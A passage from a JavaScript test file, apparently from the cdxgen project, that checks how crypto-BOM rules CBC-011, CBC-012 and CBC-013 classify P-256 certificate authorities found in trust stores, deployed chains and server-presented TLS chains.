                  { name: "cdx:crypto:trustDomain", value },
                ],
              }
            : component,
        ),
      );
    const storeFindings = await evaluateRule(rule12, rootInStore("ca-store"));
    assert.strictEqual(storeFindings.length, 1, "the root moved to CBC-012");
    assert.strictEqual(storeFindings[0]._match.name, "Repro P-256 Root A");
    assert.strictEqual(storeFindings[0].severity, "low");
    assert.strictEqual(
      (await evaluateRule(rule11, rootInStore("ca-store"))).length,
      2,
      "the intermediates stay at full severity",
    );
    assert.strictEqual(
      (await evaluateRule(rule11, rootInStore("generic"))).length,
      3,
      "a generic trustDomain is a plain scan, not a trust store",
    );
    // A CA the system distrusts, or one a store only lists, is not trusted:
    // neither rule reports it, whatever else the BOM says about its place.
    const withRoot = (...properties) =>
      makeBom(
        bom.components.map((component) =>
          component.name === "Repro P-256 Root A"
            ? {
                ...component,
                properties: [
                  ...component.properties,
                  ...properties.map(([name, value]) => ({
                    name: `cdx:crypto:${name}`,
                    value,
                  })),
                ],
              }
            : component,
        ),
      );
    const rule5 = rules.find((r) => r.id === "CBC-005");
    const classicalRoot = (...properties) => {
      const classical = withRoot(
        ["publicKeyAlgorithmOid", "1.2.840.10045.2.1"],
        ["signatureAlgorithmOid", "1.2.840.10045.4.3.2"],
        ...properties,
      );
      for (const component of classical.components) {
        if (component.name === "Repro P-256 Root A") {
          component.cryptoProperties.certificateProperties = {
            ...component.cryptoProperties.certificateProperties,
            notValidAfter: "2040-01-01T00:00:00Z",
          };
        }
      }
      return classical;
    };
    assert.strictEqual((await evaluateRule(rule5, classicalRoot())).length, 1);
    for (const [label, trust, properties] of [
      ["trust domain", "distrusted", [["trustDomain", "ca-distrusted"]]],
      [
        "blocklist beside a store",
        "distrusted",
        [
          ["sourceType", "ca-blocklist"],
          ["sourceType", "ca-store"],
          ["trustDomain", "ca-store"],
        ],
      ],
      [
        "Windows Disallowed store",
        "distrusted",
        [
          ["sourceType", "ca-blocklist"],
          ["hostStore", "LocalMachine\\\\Disallowed"],
        ],
      ],
      [
        "OpenSSL reject list",
        "distrusted",
        [
          ["sourceType", "ca-store"],
          [
            "trustRejectedPurposes",
            "clientAuth,codeSigning,emailProtection,serverAuth,timeStamping",
          ],
        ],
      ],
      [
        "deselected in ca-certificates.conf",
        "deselected",
        [
          ["sourceType", "ca-deselected"],
          ["trustDomain", "ca-store"],
        ],
      ],
      [
        "listed by p11-kit",
        "deselected",
        [
          ["sourceType", "ca-deselected"],
          ["trustDomain", "generic"],
        ],
      ],
    ]) {
      const scanned = withRoot(...properties);
      const root = scanned.components.find(
        (component) => component.name === "Repro P-256 Root A",
      );
      assert.strictEqual(certificateTrust(root), trust, label);
      assert.strictEqual(
        (await evaluateRule(rule12, scanned)).length,
        0,
        label,
      );
      assert.strictEqual(
        (await evaluateRule(rule11, scanned)).length,
        2,
        label,
      );
      assert.strictEqual(
        (await evaluateRule(rule5, classicalRoot(...properties))).length,
        trust === "distrusted" ? 0 : 1,
        label,
      );
    }
    for (const properties of [
      [
        ["sourceType", "ca-store"],
        ["trustAcceptedPurposes", "serverAuth"],
        ["trustRejectedPurposes", "codeSigning"],
      ],
      // Deselected in one store and trusted by another.
      [
        ["sourceType", "ca-deselected"],
        ["sourceType", "ca-store"],
      ],
    ]) {
      assert.strictEqual(
        (await evaluateRule(rule12, withRoot(...properties))).length,
        1,
        JSON.stringify(properties),
      );
    }
    // A distrusted leaf that names the root is no sign that it is deployed.
    const leaf = (trustDomain) => {
      const scanned = withRoot(["trustDomain", "ca-store"]);
      scanned.components.push(
        certComponent("blocked.example", [
          ["cdx:crypto:certRole", "leaf"],
          ["cdx:crypto:authorityKeyId", "ski-roota"],
          ["cdx:crypto:trustDomain", trustDomain],
        ]),
      );
      return scanned;
    };
    const named = async (rule, scanned) =>
      (await evaluateRule(rule, scanned)).map(({ _match }) => _match.name);
    assert.ok(
      (await named(rule11, leaf("generic"))).includes("Repro P-256 Root A"),
    );
    assert.ok(
      (await named(rule13, leaf("generic"))).includes("blocked.example"),
    );
    assert.deepEqual(await named(rule12, leaf("ca-distrusted")), [
      "Repro P-256 Root A",
    ]);
    assert.ok(
      !(await named(rule13, leaf("ca-distrusted"))).includes("blocked.example"),
    );

    const hostStoreBom = makeBom(
      bom.components.map((component) =>
        component.name === "Repro P-256 Root A"
          ? {
              ...component,
              properties: [
                ...component.properties,
                { name: "cdx:crypto:hostStore", value: "/etc/ssl/cert.pem" },
              ],
            }
          : component,
      ),
    );
    assert.strictEqual(
      (await evaluateRule(rule12, hostStoreBom)).length,
      1,
      "a named hostStore moves the root to CBC-012 too",
    );
    assert.strictEqual((await evaluateRule(rule11, hostStoreBom)).length, 2);
  });

  await it("CBC-011 names the server that presented an observed P-256 CA (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const chainDir = join(
      __dirname,
      "..",
      "..",
      "..",
      "test",
      "data",
      "cbom-certs",
      "generated",
    );
    // The facts of the generated intermediate, as safer-exec reports a
    // presented chain certificate.
    const record = certRecordFromDer(
      pemCertificateDerBlocks(
        readFileSync(join(chainDir, "p256-intA.pem"), "utf-8"),
      )[0],
      { location: "certs/p256-intA.pem", sourceType: "file" },
    );
    const entry = {
      name: record.name,
      subject: record.subject,
      issuer: record.issuer,
      serialNumber: record.serialHex,
      notValidBefore: record.notValidBefore,
      notValidAfter: record.notValidAfter,
      signatureAlgorithm: record.signatureAlgorithm,
      signatureAlgorithmOid: record.signatureAlgorithmOid,
      certSha256: record.certSha256,
      spkiSha256: record.spkiSha256,
      keyName: "ECDSA-P256",
      keyBits: 256,
      keyAlgorithmOid: record.keyAlgorithmOid,
      isCA: true,
    };
    const observed = observedChainComponents({
      ciphers: [
        {
          host: "localhost:18443",
          protocol: "TLSv1.2",
          cipher: "ECDHE-ECDSA-AES128-GCM-SHA256",
          chain: [entry],
        },
      ],
    });
    const findings = await evaluateRule(rule11, makeBom(observed.components));
    assert.strictEqual(findings.length, 1, "the presented P-256 intermediate");
    assert.strictEqual(findings[0]._match.name, "Repro P-256 Intermediate A");
    assert.deepEqual(
      [].concat(findings[0].evidence.presentedBy),
      ["tls://localhost:18443"],
      "the server that presented it",
    );
    assert.ok(
      findings[0].message.includes("presented by tls://localhost:18443"),
      `message: ${findings[0].message}`,
    );
  });

  await it("the issue's three chains produce the expected findings end to end (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const rule13 = rules.find((r) => r.id === "CBC-013");
    const generated = join(
      __dirname,
      "..",
      "..",
      "..",
      "test",
      "data",
      "cbom-certs",
      "generated",
    );
    const collector = new CertificateCollector();
    for (const pem of [
      "p256-rootA.pem",
      "p256-intA.pem",
      "p256-leafA.pem",
      "p256-rootB.pem",
      "p256-intB.pem",
      "p256-leafB.pem",
      "p256-intC.pem",
      "p256-leafC.pem",
    ]) {
      collector.addRecord(
        certRecordFromDer(
          pemCertificateDerBlocks(
            readFileSync(join(generated, pem), "utf-8"),
          )[0],
          { location: `certs/${pem}`, sourceType: "file" },
        ),
      );
    }
    const records = [...collector.recordsBySha.values()];
    linkFallbackIssuers(records);
    const chained = new CertificateCollector();
    chained.addRecords(records);
    const bom = makeBom(chained.build().components);
    const findings11 = await evaluateRule(rule11, bom);
    assert.deepEqual(findings11.map((f) => f._match.name).sort(), [
      "Repro P-256 Intermediate A",
      "Repro P-256 Intermediate B",
      "Repro P-256 Root A",
    ]);
    assert.strictEqual((await evaluateRule(rule12, bom)).length, 0);
    const findings13 = await evaluateRule(rule13, bom);
    assert.deepEqual(
      findings13.map((f) => f._match.name).sort(),
      ["api.example.test", "shop.example.test"],
      "the two leaves under a P-256 CA; ok.example.test's own P-256 key is not what Chrome distrusts",
    );
  });

  await it("a ca-store CA a server presents or a deployed chain carries keeps CBC-011 (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const key = (name, hash) => ({
      type: "cryptographic-asset",
      name,
      "bom-ref": `crypto/public-key/${name}@spki-sha256:${hash}`,
      cryptoProperties: { assetType: "related-crypto-material" },
      properties: [{ name: "cdx:crypto:spkiSha256", value: hash }],
    });
    const ca = (name, keyName, hash, evidence) => ({
      type: "cryptographic-asset",
      name,
      "bom-ref": `crypto/certificate/${name}@sha256:${name}`,
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: {
          relatedCryptographicAssets: [
            {
              type: "publicKey",
              ref: `crypto/public-key/${keyName}@spki-sha256:${hash}`,
            },
          ],
        },
      },
      properties: [
        { name: "cdx:crypto:certRole", value: "root" },
        { name: "cdx:crypto:sourceType", value: "ca-store" },
      ],
      ...(evidence ? { evidence } : {}),
    });
    const at = (locations) => ({
      occurrences: locations.map((location) => ({ location })),
    });
    const bundleKey = key("ECDSA-P256", "11".repeat(32));
    const chainKey = key("ECDSA-P256", "22".repeat(32));
    // A root read from the host CA bundle: trust-store shipping, so only the
    // low rule sees it.
    const shipped = ca(
      "Store Root",
      "ECDSA-P256",
      "11".repeat(32),
      at(["/etc/ssl/certs/ca-certificates.crt"]),
    );
    const storeOnly = makeBom([bundleKey, shipped]);
    assert.strictEqual(
      (await evaluateRule(rule11, storeOnly)).length,
      0,
      "a shipped root is not a presented one",
    );
    const storeFindings = await evaluateRule(rule12, storeOnly);
    assert.deepEqual(
      storeFindings.map((f) => f._match.name),
      ["Store Root"],
    );
    assert.strictEqual(storeFindings[0].severity, "low");

    // The same root, also observed presented by a server (a tracebom scan
    // merges both facts): the presentation keeps the high severity, and the
    // message names the server.
    const presented = ca(
      "Store Root",
      "ECDSA-P256",
      "11".repeat(32),
      at(["/etc/ssl/certs/ca-certificates.crt", "tls://localhost:18443"]),
    );
    const presentedFindings = await evaluateRule(
      rule11,
      makeBom([bundleKey, presented]),
    );
    assert.strictEqual(
      presentedFindings.length,
      1,
      "a tls:// occurrence keeps the CA in CBC-011",
    );
    assert.ok(
      presentedFindings[0].message.includes(
        "presented by tls://localhost:18443",
      ),
      `message: ${presentedFindings[0].message}`,
    );
    assert.strictEqual(
      (await evaluateRule(rule12, makeBom([bundleKey, presented]))).length,
      0,
      "the presented root is not reported as shipping any more",
    );

    // A CA from a file that holds a leaf is a deployed chain (the
    // fullchain.pem a server was configured with), not trust-store shipping.
    // A CA from a file with no leaf stays low.
    const chainLeaf = {
      type: "cryptographic-asset",
      name: "leaf.local",
      "bom-ref": "crypto/certificate/leaf.local@sha256:leaf",
      cryptoProperties: { assetType: "certificate" },
      properties: [{ name: "cdx:crypto:certRole", value: "leaf" }],
      evidence: at(["/etc/ssl/certs/fullchain.pem"]),
    };
    const chainCa = ca(
      "Chain Root",
      "ECDSA-P256",
      "22".repeat(32),
      at(["/etc/ssl/certs/fullchain.pem"]),
    );
    const mixed = makeBom([bundleKey, chainKey, shipped, chainCa, chainLeaf]);
    const mixedFindings = await evaluateRule(rule11, mixed);
    assert.deepEqual(
      mixedFindings.map((f) => f._match.name),
      ["Chain Root"],
      "only the CA whose file holds a leaf stays high",
    );
    assert.deepEqual(
      (await evaluateRule(rule12, mixed)).map((f) => f._match.name),
      ["Store Root"],
      "the bundle root is still the only shipping one",
    );
  });

  // The chain fixtures below build the certificates of the committed
  // p256-* files the way the end-to-end test above does, and set the
  // properties and locations the rootfs fallback reader writes for a
  // system CA store bundle: cdx:crypto:sourceType=ca-store beside
  // cdx:crypto:trustDomain=ca-store on the certificates.
  const chainPems = (pems) => {
    const collector = new CertificateCollector();
    for (const pem of pems) {
      collector.addRecord(
        certRecordFromDer(
          pemCertificateDerBlocks(
            readFileSync(
              join(
                __dirname,
                "..",
                "..",
                "..",
                "test",
                "data",
                "cbom-certs",
                "generated",
                pem,
              ),
              "utf-8",
            ),
          )[0],
          { location: `certs/${pem}`, sourceType: "file" },
        ),
      );
    }
    const records = [...collector.recordsBySha.values()];
    linkFallbackIssuers(records);
    const chained = new CertificateCollector();
    chained.addRecords(records);
    return chained.build().components;
  };
  const isCert = (component) =>
    component.cryptoProperties?.assetType === "certificate";
  const setProps = (component, entries) => ({
    ...component,
    properties: [
      ...component.properties.filter(
        (p) => !entries.some(([name]) => name === p.name),
      ),
      ...entries.map(([name, value]) => ({ name, value })),
    ],
  });
  const withoutProps = (component, names) => ({
    ...component,
    properties: component.properties.filter((p) => !names.includes(p.name)),
  });
  const located = (component, locations) => ({
    ...component,
    evidence: {
      occurrences: locations.map((location) => ({ location })),
    },
  });
  const bundle = "/etc/ssl/certs/ca-certificates.crt";
  const inBundle = (component, locations) =>
    isCert(component)
      ? located(
          setProps(component, [
            ["cdx:crypto:sourceType", "ca-store"],
            ["cdx:crypto:trustDomain", "ca-store"],
          ]),
          locations,
        )
      : component;

  await it("CBC-011 high on the chain CA and CBC-012 low on the shipped root of one bundle file (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const rule13 = rules.find((r) => r.id === "CBC-013");
    const components = chainPems([
      "p256-rootA.pem",
      "p256-intA.pem",
      "p256-leafA.pem",
    ]).map((c) => inBundle(c, [bundle]));
    const bom = makeBom(components);
    const findings11 = await evaluateRule(rule11, bom);
    assert.deepEqual(
      findings11.map((f) => f._match.name),
      ["Repro P-256 Intermediate A"],
      "the CA the leaf names as its issuer is the deployed one",
    );
    assert.strictEqual(findings11[0].severity, "high");
    const findings12 = await evaluateRule(rule12, bom);
    assert.deepEqual(
      findings12.map((f) => f._match.name),
      ["Repro P-256 Root A"],
      "the root the leaf does not name is the shipped one",
    );
    assert.strictEqual(findings12[0].severity, "low");
    const findings13 = await evaluateRule(rule13, bom);
    assert.deepEqual(
      findings13.map((f) => f._match.name),
      ["shop.example.test"],
      "the leaf keeps CBC-013",
    );
  });

  await it("CBC-011 high names the server that presents a ca-store CA, and CBC-012 stays quiet (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const presented = chainPems(["p256-rootA.pem"]).map((c) =>
      isCert(c)
        ? located(inBundle(c, [bundle]), [bundle, "tls://localhost:18443"])
        : c,
    );
    const bom = makeBom(presented);
    const findings11 = await evaluateRule(rule11, bom);
    assert.strictEqual(
      findings11.length,
      1,
      "the tls:// occurrence keeps the ca-store CA in CBC-011",
    );
    assert.strictEqual(findings11[0].severity, "high");
    assert.ok(
      findings11[0].message.includes("presented by tls://localhost:18443"),
      `message: ${findings11[0].message}`,
    );
    assert.strictEqual(
      (await evaluateRule(rule12, bom)).length,
      0,
      "no CBC-012 for the presented CA",
    );
  });

  await it("CBC-011 high on a hostStore CA a server presents, and CBC-012 stays quiet (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const presented = chainPems(["p256-rootA.pem"]).map((c) =>
      isCert(c)
        ? located(
            setProps(c, [["cdx:crypto:hostStore", "/etc/ssl/cert.pem"]]),
            ["/etc/ssl/cert.pem", "tls://localhost:18443"],
          )
        : c,
    );
    const bom = makeBom(presented);
    const findings11 = await evaluateRule(rule11, bom);
    assert.strictEqual(
      findings11.length,
      1,
      "the tls:// occurrence keeps the hostStore CA in CBC-011",
    );
    assert.strictEqual(findings11[0].severity, "high");
    assert.strictEqual(
      (await evaluateRule(rule12, bom)).length,
      0,
      "no CBC-012 for the presented CA",
    );
  });

  await it("CBC-011 high on a store intermediate whose leaf the BOM holds in another file (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const rule13 = rules.find((r) => r.id === "CBC-013");
    const split = chainPems(["p256-intA.pem", "p256-leafA.pem"]).map((c) => {
      if (!isCert(c)) {
        return c;
      }
      if (c.name === "Repro P-256 Intermediate A") {
        return located(
          setProps(c, [
            ["cdx:crypto:sourceType", "ca-store"],
            ["cdx:crypto:trustDomain", "ca-store"],
          ]),
          ["/etc/ssl/certs/intermediate.pem"],
        );
      }
      return located(c, ["/etc/ssl/certs/leaf.pem"]);
    });
    const bom = makeBom(split);
    const findings11 = await evaluateRule(rule11, bom);
    assert.deepEqual(
      findings11.map((f) => f._match.name),
      ["Repro P-256 Intermediate A"],
      "the leaf names the intermediate wherever the two files sit",
    );
    assert.strictEqual(findings11[0].severity, "high");
    assert.strictEqual(
      (await evaluateRule(rule12, bom)).length,
      0,
      "no CBC-012 for the deployed intermediate",
    );
    const findings13 = await evaluateRule(rule13, bom);
    assert.deepEqual(
      findings13.map((f) => f._match.name),
      ["shop.example.test"],
    );
  });

  await it("CBC-011 high by the issuer SPKI match when the leaf has no authorityKeyId (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const rule13 = rules.find((r) => r.id === "CBC-013");
    const split = chainPems(["p256-intA.pem", "p256-leafA.pem"]).map((c) => {
      if (!isCert(c)) {
        return c;
      }
      if (c.name === "Repro P-256 Intermediate A") {
        return located(
          setProps(c, [
            ["cdx:crypto:sourceType", "ca-store"],
            ["cdx:crypto:trustDomain", "ca-store"],
          ]),
          ["/etc/ssl/certs/intermediate.pem"],
        );
      }
      // The leaf names its issuer only by the SPKI hash.
      return located(withoutProps(c, ["cdx:crypto:authorityKeyId"]), [
        "/etc/ssl/certs/leaf.pem",
      ]);
    });
    const bom = makeBom(split);
    const findings11 = await evaluateRule(rule11, bom);
    assert.deepEqual(
      findings11.map((f) => f._match.name),
      ["Repro P-256 Intermediate A"],
      "the SPKI hash of the CA key names the deployed issuer",
    );
    assert.strictEqual(findings11[0].severity, "high");
    assert.strictEqual(
      (await evaluateRule(rule12, bom)).length,
      0,
      "no CBC-012 for the deployed intermediate",
    );
    const findings13 = await evaluateRule(rule13, bom);
    assert.deepEqual(
      findings13.map((f) => f._match.name),
      ["shop.example.test"],
      "CBC-013 reads the same SPKI hash",
    );
  });

  await it("each P-256 CA of one bundle reads exactly one of CBC-011 and CBC-012 (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const bom = makeBom(
      chainPems(["p256-rootA.pem", "p256-intA.pem", "p256-leafA.pem"]).map(
        (c) => inBundle(c, [bundle]),
      ),
    );
    const eleven = (await evaluateRule(rule11, bom)).map((f) => f._match.name);
    const twelve = (await evaluateRule(rule12, bom)).map((f) => f._match.name);
    for (const name of ["Repro P-256 Root A", "Repro P-256 Intermediate A"]) {
      assert.strictEqual(
        eleven.includes(name) !== twelve.includes(name),
        true,
        `${name} is in exactly one of CBC-011 (${eleven}) and CBC-012 (${twelve})`,
      );
    }
    assert.deepEqual(eleven, ["Repro P-256 Intermediate A"]);
    assert.deepEqual(twelve, ["Repro P-256 Root A"]);
  });

  await it("a store root with no leaf of its own stays in CBC-012 low, and P-384 material reads none of the three (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const rule13 = rules.find((r) => r.id === "CBC-013");
    // The roots-only shape of a plain image: no leaf anywhere in the BOM.
    const rootsOnly = makeBom(
      chainPems(["p256-rootA.pem", "p256-rootB.pem"]).map((c) =>
        inBundle(c, [bundle]),
      ),
    );
    assert.strictEqual(
      (await evaluateRule(rule11, rootsOnly)).length,
      0,
      "a shipped root is not a deployed one",
    );
    const findings12 = await evaluateRule(rule12, rootsOnly);
    assert.deepEqual(
      findings12.map((f) => f._match.name),
      ["Repro P-256 Root A"],
    );
    assert.strictEqual(findings12[0].severity, "low");
    // A P-384 chain beside the shipped root: the store CA that issued
    // nothing present stays low, and the P-384 pair reads none of the
    // three rules.
    const mixed = chainPems([
      "p256-rootA.pem",
      "p256-intC.pem",
      "p256-leafC.pem",
    ]).map((c) => {
      if (
        isCert(c) &&
        (c.name === "Repro P-256 Root A" ||
          c.name === "Repro P-384 Intermediate C")
      ) {
        return located(
          setProps(c, [
            ["cdx:crypto:sourceType", "ca-store"],
            ["cdx:crypto:trustDomain", "ca-store"],
          ]),
          [bundle],
        );
      }
      return c;
    });
    const mixedBom = makeBom(mixed);
    assert.strictEqual(
      (await evaluateRule(rule11, mixedBom)).length,
      0,
      "the store root that issued nothing present reads no CBC-011",
    );
    const mixed12 = await evaluateRule(rule12, mixedBom);
    assert.deepEqual(
      mixed12.map((f) => f._match.name),
      ["Repro P-256 Root A"],
      "the store root that issued nothing present stays in CBC-012",
    );
    assert.strictEqual(
      (await evaluateRule(rule13, mixedBom)).length,
      0,
      "a P-256 leaf under a P-384 CA reads no CBC-013",
    );
  });

  await it("a null authorityKeyId does not match a CA with no subjectKeyId, which reads CBC-012 (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const rule13 = rules.find((r) => r.id === "CBC-013");
    const unlinked = chainPems(["p256-rootA.pem", "p256-leafA.pem"]).map(
      (c) => {
        if (!isCert(c)) {
          return c;
        }
        if (c.name === "Repro P-256 Root A") {
          return withoutProps(inBundle(c, [bundle]), [
            "cdx:crypto:subjectKeyId",
          ]);
        }
        // The leaf in its own file carries no issuer fact at all.
        return withoutProps(c, [
          "cdx:crypto:authorityKeyId",
          "cdx:crypto:issuerSpkiSha256",
          "cdx:crypto:unverifiedIssuerSpkiSha256",
        ]);
      },
    );
    const bom = makeBom(unlinked);
    assert.strictEqual(
      (await evaluateRule(rule11, bom)).length,
      0,
      "no CBC-011 without a key id on either side",
    );
    const findings12 = await evaluateRule(rule12, bom);
    assert.deepEqual(
      findings12.map((f) => f._match.name),
      ["Repro P-256 Root A"],
      "the CA stays in the trust-store rule",
    );
    assert.strictEqual(findings12[0].severity, "low");
    assert.strictEqual(
      (await evaluateRule(rule13, bom)).length,
      0,
      "no CBC-013 without an issuer fact on the leaf",
    );
  });

  await it("a project directory name does not move the P-256 CA to CBC-012 (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const caPem = join(
      __dirname,
      "..",
      "..",
      "..",
      "test",
      "data",
      "cbom-certs",
      "generated",
      "p256-rootA.pem",
    );
    const { createCryptoCertsBom } = await esmock("../../cli/managedBom.js", {
      "../../inventory/plugins.js": {
        resolvePluginBinary: () => undefined,
        getPluginToolComponents: () => [],
      },
    });
    const scanProject = async (relativePath) => {
      const dir = mkdtempSync(join(tmpdir(), "cdxgen-ca-store-layout-"));
      try {
        const target = join(dir, "project", relativePath);
        mkdirSync(dirname(target), { recursive: true });
        copyFileSync(caPem, target);
        const bom = await createCryptoCertsBom(join(dir, "project"), {
          multiProject: true,
        });
        return bom.bomJson.components;
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    };
    // Two layouts that differ only in the directory name: a plain one,
    // and one whose name is a system CA store location.
    for (const layout of ["deploy/certs", "deploy/ca-certificates"]) {
      const components = await scanProject(
        join(layout, "internal-root-ca.pem"),
      );
      assert.ok(
        components.some((c) => c.cryptoProperties?.assetType === "certificate"),
        `the scan of ${layout} reads the CA`,
      );
      const presented = await evaluateRule(rule11, makeBom(components));
      assert.deepEqual(
        presented.map((f) => f._match.name),
        ["Repro P-256 Root A"],
        `a CA under ${layout} is one a bundle ships, at full severity`,
      );
      assert.strictEqual(presented[0].severity, "high");
      assert.strictEqual(
        (await evaluateRule(rule12, makeBom(components))).length,
        0,
        `no CBC-012 for the project directory ${layout}`,
      );
    }
    // The control: the same CA inside a system CA store location of the
    // scanned tree is trust-store shipping and stays at low severity.
    const stored = await scanProject(
      join("etc", "ssl", "certs", "internal-root-ca.pem"),
    );
    assert.strictEqual(
      (await evaluateRule(rule11, makeBom(stored))).length,
      0,
      "a system CA store location is not a presented CA",
    );
    const trustStore = await evaluateRule(rule12, makeBom(stored));
    assert.strictEqual(
      trustStore.length,
      1,
      `CBC-012 findings: ${trustStore.map((f) => f._match.name)}`,
    );
    assert.strictEqual(trustStore[0].severity, "low");
    assert.strictEqual(trustStore[0]._match.name, "Repro P-256 Root A");
  });

  await it("a project keyring directory does not move the P-256 CA to CBC-012 (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    const rule12 = rules.find((r) => r.id === "CBC-012");
    const caPem = join(
      __dirname,
      "..",
      "..",
      "..",
      "test",
      "data",
      "cbom-certs",
      "generated",
      "p256-rootA.pem",
    );
    const dir = mkdtempSync(join(tmpdir(), "cdxgen-keyring-layout-"));
    try {
      const target = join(
        dir,
        "project",
        "deploy",
        "keyrings",
        "internal-root-ca.pem",
      );
      mkdirSync(dirname(target), { recursive: true });
      copyFileSync(caPem, target);
      // The plugin's certs mode derives the trust domain from directory
      // names anywhere in the path, so a report for a project's own
      // deploy/keyrings directory names apt. The stub reports the facts of
      // the fixture the way the plugin's certificates mode does, key facts
      // included, so the P-256 key component is built and both readers
      // agree on one component.
      const identity = recordsFromEntries(
        classifyCryptoFile(readFileSync(caPem)).entries,
        { location: "ca.pem" },
      )[0];
      const plugin = "/stand-in/trustinspector";
      const report = {
        schema: "trustinspector/report-2",
        tool: "trustinspector",
        toolVersion: "4.2.0",
        materials: [
          {
            kind: "certificate",
            path: target,
            name: identity.name,
            subject: identity.subject,
            issuer: identity.issuer,
            serialHex: identity.serialHex,
            certSha256: identity.certSha256,
            spkiSha256: identity.spkiSha256,
            spkiSha256Base64: identity.spkiSha256Base64,
            version: identity.version,
            isCA: true,
            selfSigned: true,
            role: identity.role,
            subjectKeyId: identity.subjectKeyId,
            notValidBefore: identity.notValidBefore,
            notValidAfter: identity.notValidAfter,
            keyName: identity.keyName,
            keyBits: identity.keyBits,
            keyCurveOid: identity.keyCurveOid,
            keyAlgorithmOid: identity.keyAlgorithmOid,
            signatureAlgorithm: identity.signatureAlgorithm,
            signatureAlgorithmOid: identity.signatureAlgorithmOid,
            keyUsage: identity.keyUsage,
            trustDomain: "apt",
            sourceType: "apt",
            fileExtension: "pem",
          },
        ],
      };
      const { createCryptoCertsBom } = await esmock(
        "../../cli/managedBom.js",
        {
          "../../inventory/plugins.js": {
            resolvePluginBinary: (name) =>
              name === "trustinspector" ? plugin : undefined,
            getPluginToolComponents: () => [],
          },
        },
        {
          "../../core/fs.js": {
            safeSpawnSync: (command, args, options) =>
              command === plugin
                ? { status: 0, stdout: JSON.stringify(report), stderr: "" }
                : safeSpawnSync(command, args, options),
          },
        },
      );
      const bom = await createCryptoCertsBom(join(dir, "project"), {
        multiProject: true,
      });
      const components = bom.bomJson.components;
      assert.ok(
        components.some((c) => c.cryptoProperties?.assetType === "certificate"),
        "the scan reads the CA",
      );
      const trustStore = await evaluateRule(rule12, makeBom(components));
      assert.strictEqual(
        trustStore.length,
        0,
        `no CBC-012 for the project keyring directory: ${trustStore.map((f) => f._match.name)}`,
      );
      const presented = await evaluateRule(rule11, makeBom(components));
      assert.deepEqual(
        presented.map((f) => f._match.name),
        ["Repro P-256 Root A"],
        "the CA under deploy/keyrings is a deployed one, at full severity",
      );
      assert.strictEqual(presented[0].severity, "high");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  await it("CBC-013 reads unverifiedIssuerSpkiSha256 and the message names the server (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule13 = rules.find((r) => r.id === "CBC-013");
    const intKey = {
      type: "cryptographic-asset",
      name: "ECDSA-P256",
      "bom-ref": `crypto/public-key/ECDSA-P256@spki-sha256:${"aa".repeat(32)}`,
      cryptoProperties: { assetType: "related-crypto-material" },
      properties: [{ name: "cdx:crypto:spkiSha256", value: "aa".repeat(32) }],
    };
    const leafOf = (issuerProperty) => ({
      type: "cryptographic-asset",
      name: "shop.example.test",
      "bom-ref": "crypto/certificate/shop@sha256:shop",
      cryptoProperties: { assetType: "certificate" },
      properties: [
        { name: "cdx:crypto:certRole", value: "leaf" },
        issuerProperty,
      ],
    });
    // An unverified issuer hash (the signature could not be checked, so the
    // reader could not confirm the link) still identifies the P-256 issuer.
    const unverified = await evaluateRule(
      rule13,
      makeBom([
        intKey,
        leafOf({
          name: "cdx:crypto:unverifiedIssuerSpkiSha256",
          value: "aa".repeat(32),
        }),
      ]),
    );
    assert.strictEqual(unverified.length, 1, "the unverified hash matches");
    const unrelated = await evaluateRule(
      rule13,
      makeBom([
        intKey,
        leafOf({
          name: "cdx:crypto:unverifiedIssuerSpkiSha256",
          value: "bb".repeat(32),
        }),
      ]),
    );
    assert.strictEqual(
      unrelated.length,
      0,
      "a hash no P-256 key owns stays out",
    );
  });

  await it("a P-256 CA key named for agreement still counts (issue 4977)", async () => {
    const rules = await builtInRules();
    const rule11 = rules.find((r) => r.id === "CBC-011");
    // A CA whose key usage is keyAgreement only is named ECDH-P256 (the
    // recorded use decides the family), and Chrome distrusts the key
    // material all the same.
    const key = {
      type: "cryptographic-asset",
      name: "ECDH-P256",
      "bom-ref": `crypto/public-key/ECDH-P256@spki-sha256:${"cc".repeat(32)}`,
      cryptoProperties: { assetType: "related-crypto-material" },
      properties: [{ name: "cdx:crypto:spkiSha256", value: "cc".repeat(32) }],
    };
    const caCert = {
      type: "cryptographic-asset",
      name: "Agreement Root",
      "bom-ref": "crypto/certificate/Agreement Root@sha256:agree",
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: {
          subjectPublicKeyRef: `crypto/public-key/ECDH-P256@spki-sha256:${"cc".repeat(32)}`,
        },
      },
